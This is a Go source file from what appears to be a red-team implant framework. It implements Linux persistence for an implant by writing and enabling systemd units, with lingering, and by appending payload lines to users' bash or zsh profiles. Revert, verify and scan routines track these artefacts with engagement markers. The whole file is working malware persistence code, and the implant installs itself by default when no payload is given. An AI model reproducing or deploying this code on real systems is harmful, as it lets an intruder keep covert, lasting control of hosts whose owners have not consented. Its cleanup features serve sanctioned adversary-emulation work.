//go:build linux

package command

import (
	"errors"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"strings"

	"internal/sync-mesh/pkg/persistwire"
)

// systemdUnitFamily is the Linux implementation of the "systemd-unit"
// execFamily: the console resolves a systemd-user or systemd-system
// technique down to this one family key (pkg/persist/technique.go), and this
// type is the entire agent-side knowledge of what that means.
type systemdUnitFamily struct{}

func (systemdUnitFamily) apply(params map[string]string) (persistwire.Artefacts, error) {
	payload := params["payload"]
	if payload == "" {
		// Fallback default: the console supplied nothing, so fall back to
		// the implant copying itself in rather than refusing outright.
		// linuxTargetBinary (persist.go) is no longer the technique's
		// identity — the catalogue (pkg/persist) carries that now — only
		// this last-resort default.
		payload = linuxTargetBinary()
	}
	name := nonEmpty(params["name"], linuxServiceName)
	scope := nonEmpty(params["scope"], "user")
	description := params["description"]
	marker := params["marker"]

	unitPath, err := systemdUnitPath(scope, name)
	if err != nil {
		return nil, err
	}
	// payload, description and marker are about to be written straight into
	// unit-file text (systemdUnitContent). In the console-driven flow they
	// already passed pkg/persist.Resolve's wider refusal list, but `persist
	// apply` is directly invocable and must not assume that happened — the
	// same premise behind the name check systemdUnitPath just ran.
	for _, f := range [...]struct{ field, value string }{
		{"payload", payload}, {"description", description}, {"marker", marker},
	} {
		if err := refuseUnitFieldInjection(f.field, f.value); err != nil {
			return nil, err
		}
	}
	if err := os.MkdirAll(filepath.Dir(unitPath), unitDirMode); err != nil {
		return nil, fmt.Errorf("creating unit directory for %s: %w", unitPath, err)
	}
	content := systemdUnitContent(payload, description, marker)
	if err := os.WriteFile(unitPath, []byte(content), unitFileMode); err != nil {
		return nil, fmt.Errorf("writing unit %s: %w", unitPath, err)
	}
	// The file is real on the host from here on, whatever happens next. Every
	// error return below this line carries this same artefact alongside it —
	// R28: a descriptor that disagrees with its own error text (nil here,
	// "written to X" in the message) is one the teardown ledger cannot act
	// on, which for this tool is the one outcome worse than the activation
	// failure itself.
	arts := persistwire.Artefacts{{Kind: persistwire.KindDiscrete, Locator: unitPath}}

	sysctl := systemctlArgsForScope(scope)
	if _, lerr := exec.LookPath("systemctl"); lerr != nil {
		// The unit is on disk but there is nothing to activate it with —
		// report honestly rather than claiming it is running. Mirrors
		// loadLaunchAgent's handling of a launchctl rejection in persist.go:
		// a write that lands but an activation that fails is a failure, not
		// a partial success.
		return arts, fmt.Errorf("unit written to %s but systemctl is not available: %w", unitPath, lerr)
	}
	if out, rerr := exec.Command("systemctl", append(sysctl, "daemon-reload")...).CombinedOutput(); rerr != nil {
		return arts, fmt.Errorf("unit written to %s but systemctl daemon-reload failed: %s", unitPath, strings.TrimSpace(string(out)))
	}
	if out, rerr := exec.Command("systemctl", append(sysctl, "enable", "--now", name)...).CombinedOutput(); rerr != nil {
		return arts, fmt.Errorf("unit written to %s but systemctl enable --now failed: %s", unitPath, strings.TrimSpace(string(out)))
	}
	if scope == "user" {
		if user := os.Getenv("USER"); user != "" {
			run("loginctl", "enable-linger", user) // best effort: survives logout, not fatal if unavailable
		}
	}
	return arts, nil
}

func (systemdUnitFamily) revert(arts persistwire.Artefacts) error {
	var problems []string
	for _, a := range arts {
		if a.Kind != persistwire.KindDiscrete {
			problems = append(problems, fmt.Sprintf("%s: systemd-unit only produces discrete artefacts, got %q", a.Locator, a.Kind))
			continue
		}
		scope, name, err := scopeAndNameFromUnitPath(a.Locator)
		if err != nil {
			problems = append(problems, err.Error())
			continue
		}
		sysctl := systemctlArgsForScope(scope)
		// Best effort: the unit may already be stopped or disabled, or
		// systemctl may be gone entirely. Neither changes the goal checked
		// below — whether the file itself comes off disk — which is the
		// one thing revert must not get wrong.
		run("systemctl", append(sysctl, "stop", name)...)
		run("systemctl", append(sysctl, "disable", name)...)

		if rerr := os.Remove(a.Locator); rerr != nil && !os.IsNotExist(rerr) {
			problems = append(problems, fmt.Sprintf("removing %s: %v", a.Locator, rerr))
			continue
		}
		run("systemctl", append(sysctl, "daemon-reload")...)
	}
	if len(problems) > 0 {
		return fmt.Errorf("revert incomplete: %s", strings.Join(problems, "; "))
	}
	return nil
}

func (systemdUnitFamily) verify(arts persistwire.Artefacts) (persistwire.Verdict, error) {
	if len(arts) == 0 {
		return persistwire.VerdictUnknown, fmt.Errorf("no artefacts in descriptor")
	}
	sawPresent, sawAbsent := false, false
	for _, a := range arts {
		if a.Kind != persistwire.KindDiscrete {
			return persistwire.VerdictUnknown, fmt.Errorf("%s: systemd-unit only produces discrete artefacts, got %q", a.Locator, a.Kind)
		}
		_, statErr := os.Stat(a.Locator)
		switch {
		case statErr == nil:
			sawPresent = true
		case os.IsNotExist(statErr):
			sawAbsent = true
		default:
			// Permission denied or similar: this probe could not look, so
			// it must not be read as "it is gone" (persistwire.Verdict).
			return persistwire.VerdictUnknown, nil
		}
	}
	// Present and absent together is UNKNOWN, not "mostly there"; see
	// combineVerdicts, where that decision lives for both families.
	return combineVerdicts(sawPresent, sawAbsent), nil
}

func (systemdUnitFamily) locate(params map[string]string) (locateResult, error) {
	name := nonEmpty(params["name"], linuxServiceName)
	scope := nonEmpty(params["scope"], "user")

	unitPath, err := systemdUnitPath(scope, name)
	if err != nil {
		return locateResult{Reason: err.Error()}, nil
	}

	if !binaryExists("systemctl") {
		// No systemctl means the broad search this family's occupancy
		// check depends on (I1) cannot run at all — the SAME "could not
		// ask" shape systemdUnitOccupied reports when systemctl runs but
		// fails to reach a manager (R71), not the weaker "nothing found"
		// this branch used to report (R78). A missing binary is STRICTLY
		// LESS information than a reachable-but-failing one, so it must
		// not be treated as MORE conclusive — leaving it as occupied=
		// statExists(unitPath) meant a bus failure refused conservatively
		// while a missing binary, worse off for information, still
		// proceeded and reported the locator free. The own-path stat
		// still runs first, because a real file sitting at exactly the
		// path this family would write to is a genuine collision worth
		// naming even without systemctl to widen the search.
		if statExists(unitPath) {
			return locateResult{Occupied: true, Reason: "occupied by " + unitPath}, nil
		}
		return locateResult{Occupied: true, Reason: "could not determine occupancy, refusing conservatively (systemctl not found in PATH)"}, nil
	}
	occupied, detail := systemdUnitOccupied(scope, name, unitPath)
	// detail already carries its own "occupied by X" / "could not
	// determine occupancy" clause when occupied is true (unlike
	// withOccupiedLocator's generic form, which would wrongly assert a
	// collision AT fallback for the could-not-ask case, when the honest
	// fact is that the search allowing that statement to be made never
	// ran).
	appendDetail := func(reason string) string { return appendOccupancyDetail(reason, detail) }
	if scope == "system" && !isRoot() {
		return locateResult{Occupied: occupied, Reason: appendDetail("scope=system needs root")}, nil
	}
	feasible := dirCreatable(unitPath)
	return locateResult{
		Feasible: feasible,
		Occupied: occupied,
		Reason:   appendDetail(reasonIf(feasible, "systemd-unit location creatable", "systemd-unit location not writable")),
	}, nil
}

// systemdUnitOccupied is I1's fix: Review Focus 1 is "clobbering a real
// unit and then deleting it on remove is the worst outcome this tool can
// have", and stat-ing only the one directory this family would itself
// write to misses every other directory in systemd's own unit search path
// — /usr/lib/systemd/<scope>, /lib/systemd/<scope>, /run/systemd/<scope>
// (plus /etc/systemd/user for user scope) — which is where essentially
// every legitimate unit lives. Writing over a vendor unit's name there
// does not fail; it OVERRIDES it, `enable --now` then runs the payload in
// the real service's place, and revert's stop/disable + os.Remove leaves
// the real service stopped with its enablement symlinks gone.
//
// `systemctl cat` is asked instead of a directory stat because it
// resolves the FULL search path the same way systemd itself would at
// enable/start time, and — unlike `list-unit-files`, which only lists
// units systemd has already indexed — it also names the resolved
// fragment path in its own output (the "# /path" header line), which the
// returned detail needs: ProbeVerdict's own doc (R77) requires Reason to
// name the collision for an actual match, and to say plainly that the
// check could not run for the could-not-ask case below — both handled
// here, in the two different detail strings this function returns.
//
// R71: the EARLIER version of this comment claimed `cat` "needs no bus
// connection and no root for a read" — pinned by no test, and wrong.
// Measured on a real systemd 259 host: `--system cat` on a real vendor
// unit succeeds as a non-root user without issue, but `--user cat`
// returns exit 1 with stderr "Failed to connect to bus: ..." the moment
// the session bus is unreachable (no login session, DBUS_SESSION_BUS_
// ADDRESS/XDG_RUNTIME_DIR both unset) — exactly the environment a
// system-scope persisted implant's own child processes can have. `cat`
// returns exit 1 for THAT and for a genuine "no such unit anywhere on the
// search path" alike, and they must not be read the same way: one means
// the broad search ran and found nothing, the other means it never ran
// at all. The two are told apart by stderr, which carries a fixed,
// untranslated sentence for the genuine case ("No files found for
// X.service.", measured on the same host, for THIS name — R79 anchors
// the match to it rather than a loose substring) that a bus failure, a
// missing `cat` subcommand on an old systemd, or any other unexpected
// failure will not produce.
//
// When the broad search could not run, this reports occupied=true rather
// than propagating "unknown" through Occupied (ProbeVerdict/locateResult
// carry only two booleans and a string, by design — a third state is an
// interface change outside this fix's remit). The two wrong directions
// are not symmetric: a false "occupied" costs the operator a rename to a
// different, genuinely free name (recoverable), while a false "free"
// proceeds to install over whatever is actually at that name and, on
// remove, stops and deletes the enablement symlinks of a service this
// family never created — Review Focus 1's named outcome, and not
// recoverable by the operator at all. Reporting occupied is the only
// answer available here that cannot produce that outcome.
//
// fallback is still consulted when systemctl's own answer definitively
// resolves to nothing (the "No files found for" case, not the
// could-not-ask case): an unreadable or not-yet-reloaded leftover file at
// exactly the path this family would write to is a real collision
// systemctl itself might not see either (e.g. permission denied reading
// it).
func systemdUnitOccupied(scope, name, fallback string) (occupied bool, detail string) {
	cmd := exec.Command("systemctl", append(systemctlArgsForScope(scope), "cat", name+".service")...)
	out, err := cmd.Output()
	var stderrText, errText string
	if err != nil {
		errText = err.Error()
		if exitErr, ok := err.(*exec.ExitError); ok {
			stderrText = string(exitErr.Stderr)
		}
	}
	// ONE place decides, and it is pure: see occupancyFromSystemctlCat for why
	// the middle outcome reports occupancy rather than freedom, and for the two
	// measured details (systemd's doubled bus error, the exact-sentence anchor).
	return occupancyFromSystemctlCat(
		err == nil, string(out), stderrText, errText, name, fallback,
		// DEFERRED, not evaluated here: see occupancyFromSystemctlCat for why a
		// stat on this path is worth not making when the answer is already known.
		func() bool { return statExists(fallback) })
}

func (systemdUnitFamily) scan() ([]scanHit, error) {
	dirs := []string{"/etc/systemd/system"}
	var problems []string
	if home := os.Getenv("HOME"); home != "" {
		dirs = append([]string{filepath.Join(home, ".config", "systemd", "user")}, dirs...)
	} else {
		// C1: dropping the user unit directory here silently narrows the
		// sweep to system scope alone — $HOME unset is the normal
		// environment for a rascal persisted as a system-scope systemd
		// service (systemd sets no HOME for a root service), so this is
		// exactly the case where the user directory going unexamined must
		// be reported, not swallowed.
		problems = append(problems, "the user unit directory could not be anchored, $HOME is unset")
	}

	var hits []scanHit
	for _, dir := range dirs {
		entries, err := os.ReadDir(dir)
		if err != nil {
			if !os.IsNotExist(err) {
				problems = append(problems, fmt.Sprintf("%s: %v", dir, err))
			}
			continue
		}
		for _, e := range entries {
			if e.IsDir() || !strings.HasSuffix(e.Name(), ".service") {
				continue
			}
			path := filepath.Join(dir, e.Name())
			marker := ""
			body, rerr := os.ReadFile(path)
			switch {
			case rerr == nil:
				marker = extractMarker(unitDescription(string(body)))
			case os.IsNotExist(rerr):
				// Listed by ReadDir a moment ago, gone by the time this
				// reached it (a concurrent revert, or the admin cleaning
				// up) — the same reason the directory-level ReadDir error
				// above skips IsNotExist: there is no artefact left at
				// this locator to report at all, so no hit and no
				// problem, not an unexamined one.
				continue
			default:
				// R72/C1: an unreadable unit file — a 0600 root-owned
				// unit under /etc/systemd/system scanned by a non-root
				// implant — must fold into problems the same way the
				// directory-level read error four lines up does. The hit
				// is still emitted (the locator is real, not invisible),
				// but with no marker to show for it, so discover must not
				// read the empty marker as "no engagement marker here";
				// the entry in problems is what says it was never read.
				problems = append(problems, fmt.Sprintf("%s: %v", path, rerr))
			}
			hits = append(hits, scanHit{Locator: path, Marker: marker})
		}
	}
	if len(problems) > 0 {
		return hits, fmt.Errorf("%s", strings.Join(problems, "; "))
	}
	return hits, nil
}

func init() { execFamilies["systemd-unit"] = systemdUnitFamily{} }

// artefactKind reports what this family's apply actually writes — the
// persistwire.Artefacts{{Kind: persistwire.KindDiscrete, ...}} literal
// above, in apply itself. A new unit file, never an edit to one that
// already belonged to someone else.
func (systemdUnitFamily) artefactKind() persistwire.ArtefactKind { return persistwire.KindDiscrete }

// ---------------------------------------------------------------------------
// shell-profile family: the thin I/O layer. Every decision — what the
// locator is, what the inserted line looks like, what must be refused, how
// to append and strip it byte-exactly — is made by the pure helpers in
// persist_apply.go; this type only calls os.ReadFile/os.WriteFile/os.Stat
// around them. See persist_apply.go's shell-profile section banner for why
// the pure/impure split exists.
// ---------------------------------------------------------------------------

type shellProfileFamily struct{}

func (shellProfileFamily) apply(params map[string]string) (persistwire.Artefacts, error) {
	payload := params["payload"]
	if payload == "" {
		payload = linuxTargetBinary()
	}
	profile := nonEmpty(params["profile"], "bashrc")
	marker := params["marker"]

	for _, f := range [...]struct{ field, value string }{
		{"payload", payload}, {"marker", marker},
	} {
		if err := refuseShellProfileLineInjection(f.field, f.value); err != nil {
			return nil, err
		}
	}

	path, err := shellProfilePath(profile)
	if err != nil {
		return nil, err
	}
	line := shellProfileLine(payload, marker)

	existed := true
	content, rerr := os.ReadFile(path)
	if rerr != nil {
		if !os.IsNotExist(rerr) {
			return nil, fmt.Errorf("reading %s: %w", path, rerr)
		}
		existed = false
	}

	// stripShellProfileLine succeeding here means our line is already the
	// trailing line — the shape exactly two consecutive applies with
	// nothing in between would leave, which is the only case this method
	// can tell apart from "not installed yet" without remembering anything
	// across calls (apply carries no state of its own; see the task report).
	// original is then the file's content before THIS line existed either
	// way: computed by stripping it back out when already present, or
	// simply what was just read when it is not.
	original, alreadyInstalled := stripShellProfileLine(content, line)
	if !alreadyInstalled {
		original = content
	}
	prev := shellProfilePrevious{existed: existed, hash: shellProfileContentHash(original), line: line}

	if !alreadyInstalled {
		if err := os.WriteFile(path, appendShellProfileLine(content, line), profileFileMode); err != nil {
			return nil, fmt.Errorf("writing %s: %w", path, err)
		}
	}
	// R28 checked this family for the same defect systemdUnitFamily.apply
	// had: a write that lands followed by a later step that fails, with the
	// descriptor for what was written discarded. This family has no such
	// later step — the write above, when it happens at all, is the last
	// thing that can fail, and the artefact below is returned unconditionally
	// right after it succeeds. Keep it that way: any step added after this
	// write would need to carry this artefact forward on its own error path
	// too, the way systemdUnitFamily.apply now does for systemctl.

	// PreviousExisted is always true here, never existed from above:
	// Previous is never empty for this family (it always carries at least
	// the hash and the line), and persistwire's own validate refuses a
	// non-empty Previous paired with PreviousExisted: false. The real
	// existed/absent fact travels inside shellProfilePrevious instead —
	// see its doc comment in persist_apply.go.
	return persistwire.Artefacts{{
		Kind:            persistwire.KindSlot,
		Locator:         path,
		Previous:        prev.encode(),
		PreviousExisted: true,
	}}, nil
}

func (shellProfileFamily) revert(arts persistwire.Artefacts) error {
	var problems []string
	for _, a := range arts {
		if a.Kind != persistwire.KindSlot {
			problems = append(problems, fmt.Sprintf("%s: shell-profile only produces slot artefacts, got %q", a.Locator, a.Kind))
			continue
		}
		if _, err := shellProfileFromPath(a.Locator); err != nil {
			problems = append(problems, err.Error())
			continue
		}
		prev, err := decodeShellProfilePrevious(a.Previous)
		if err != nil {
			problems = append(problems, fmt.Sprintf("%s: %v", a.Locator, err))
			continue
		}

		current, rerr := os.ReadFile(a.Locator)
		if rerr != nil {
			if os.IsNotExist(rerr) {
				// Already gone: the goal state (nothing left on disk) holds.
				continue
			}
			problems = append(problems, fmt.Sprintf("reading %s: %v", a.Locator, rerr))
			continue
		}

		original, ok := stripShellProfileLine(current, prev.line)
		if !ok {
			problems = append(problems, fmt.Sprintf(
				"%s: our line is not where install left it — changed since install, refusing to rewrite it", a.Locator))
			continue
		}
		if shellProfileContentHash(original) != prev.hash {
			problems = append(problems, fmt.Sprintf(
				"%s: content besides our line no longer matches what install recorded — changed since install, refusing to rewrite it", a.Locator))
			continue
		}

		if !prev.existed && len(original) == 0 {
			// Nothing existed here before install, and nothing but our own
			// line exists now: removing the line leaves nothing worth
			// keeping, so remove the file entirely rather than leave an
			// empty one where there was none.
			if rerr := os.Remove(a.Locator); rerr != nil && !os.IsNotExist(rerr) {
				problems = append(problems, fmt.Sprintf("removing %s: %v", a.Locator, rerr))
			}
			continue
		}
		// os.WriteFile's perm argument only applies when the file does not
		// already exist; for a file that was already there (the common
		// case for a dotfile), its existing mode bits are left exactly as
		// they were.
		if werr := os.WriteFile(a.Locator, original, profileFileMode); werr != nil {
			problems = append(problems, fmt.Sprintf("restoring %s: %v", a.Locator, werr))
		}
	}
	if len(problems) > 0 {
		return fmt.Errorf("revert incomplete: %s", strings.Join(problems, "; "))
	}
	return nil
}

func (shellProfileFamily) verify(arts persistwire.Artefacts) (persistwire.Verdict, error) {
	if len(arts) == 0 {
		return persistwire.VerdictUnknown, fmt.Errorf("no artefacts in descriptor")
	}
	sawPresent, sawAbsent := false, false
	for _, a := range arts {
		if a.Kind != persistwire.KindSlot {
			return persistwire.VerdictUnknown, fmt.Errorf("%s: shell-profile only produces slot artefacts, got %q", a.Locator, a.Kind)
		}
		// Same reason revert checks this before touching the filesystem:
		// `persist verify` is directly invocable, and a forged descriptor's
		// Locator and Previous.line are otherwise unconstrained — without
		// this check, verify would read ANY path the agent can reach and
		// report whether it contains an attacker-chosen line, a read
		// oracle over arbitrary host files, not a narrower version of the
		// same probe apply/revert perform.
		if _, err := shellProfileFromPath(a.Locator); err != nil {
			return persistwire.VerdictUnknown, err
		}
		prev, err := decodeShellProfilePrevious(a.Previous)
		if err != nil {
			return persistwire.VerdictUnknown, fmt.Errorf("%s: %v", a.Locator, err)
		}
		content, rerr := os.ReadFile(a.Locator)
		switch {
		case rerr == nil:
			if containsShellProfileLine(content, prev.line) {
				sawPresent = true
			} else {
				sawAbsent = true
			}
		case os.IsNotExist(rerr):
			sawAbsent = true
		default:
			// Permission denied or similar: this probe could not look, so
			// it must not be read as "it is gone" (persistwire.Verdict).
			return persistwire.VerdictUnknown, nil
		}
	}
	// Present and absent together is UNKNOWN, not "mostly there"; see
	// combineVerdicts, where that decision lives for both families.
	return combineVerdicts(sawPresent, sawAbsent), nil
}

func (shellProfileFamily) locate(params map[string]string) (locateResult, error) {
	profile := nonEmpty(params["profile"], "bashrc")
	path, err := shellProfilePath(profile)
	if err != nil {
		return locateResult{Reason: err.Error()}, nil
	}
	payload := params["payload"]
	if payload == "" {
		payload = linuxTargetBinary()
	}
	line := shellProfileLine(payload, params["marker"])

	// Occupied asks "would an apply with these exact params be a no-op",
	// not "does the file exist" — a profile file almost always already
	// exists, full of the user's own unrelated content, and that is not a
	// collision the way an already-taken unit name is. The question that
	// matters here is whether this exact technique (and marker) is already
	// installed at this locator.
	content, rerr := os.ReadFile(path)
	occupied := rerr == nil && containsShellProfileLine(content, line)

	feasible := dirCreatable(path)
	return locateResult{
		Feasible: feasible,
		Occupied: occupied,
		Reason:   withOccupiedLocator(occupied, path, reasonIf(feasible, "shell-profile location writable", "shell-profile location not writable")),
	}, nil
}

func (shellProfileFamily) scan() ([]scanHit, error) {
	if os.Getenv("HOME") == "" {
		// C1: a scan that cannot anchor its known paths must say so, not
		// return a quiet zero hits — scanOneFamily (pkg/persist/discover.go)
		// reads a nil-error, zero-hit scan as "nothing here", and $HOME
		// unset is the NORMAL environment for a rascal persisted as a
		// system-scope systemd service (systemd sets no HOME for a root
		// service) — exactly the implant an operator runs `discover`
		// through after losing the ledger.
		return nil, errors.New("shell-profile: $HOME is unset, cannot anchor its known paths")
	}
	var hits []scanHit
	var problems []string
	for _, profile := range []string{"bashrc", "zshrc"} {
		path, err := shellProfilePath(profile)
		if err != nil {
			problems = append(problems, fmt.Sprintf("%s: %v", profile, err))
			continue
		}
		content, rerr := os.ReadFile(path)
		if rerr != nil {
			if os.IsNotExist(rerr) {
				continue // genuinely absent: nothing at this locator to report
			}
			// C1: an unreadable file (EACCES or similar) is NOT absent —
			// reporting zero hits for it would read as a clean sweep. Fold
			// it into problems instead, the same way systemd-unit's scan
			// now folds its own unreadable directory.
			problems = append(problems, fmt.Sprintf("%s: %v", path, rerr))
			continue
		}
		// I2: one scanHit per MARKED LINE, not one per file. A file
		// carrying two marked lines — two engagements both appending to
		// ~/.bashrc, or one engagement installing two different payloads
		// into the same profile (occupied compares the whole rendered
		// line, so this is allowed) — previously collapsed to the FIRST
		// line's marker alone, which misclassifies every other line's
		// engagement as a false unknown-third-party in exactly the
		// ledgerless-recovery scenario discover exists for.
		var markedAny bool
		for _, l := range strings.Split(string(content), "\n") {
			if m := extractShellProfileMarker(l); m != "" {
				hits = append(hits, scanHit{Locator: path, Marker: m})
				markedAny = true
			}
		}
		if !markedAny {
			hits = append(hits, scanHit{Locator: path, Marker: ""})
		}
	}
	if len(problems) > 0 {
		return hits, fmt.Errorf("%s", strings.Join(problems, "; "))
	}
	return hits, nil
}

func init() { execFamilies["shell-profile"] = shellProfileFamily{} }

// artefactKind reports what this family's apply actually writes — the
// persistwire.Artefacts{{Kind: persistwire.KindSlot, ...}} literal returned
// above, in apply itself. An appended line in a file that already belonged
// to the user, never a brand-new one.
func (shellProfileFamily) artefactKind() persistwire.ArtefactKind { return persistwire.KindSlot }
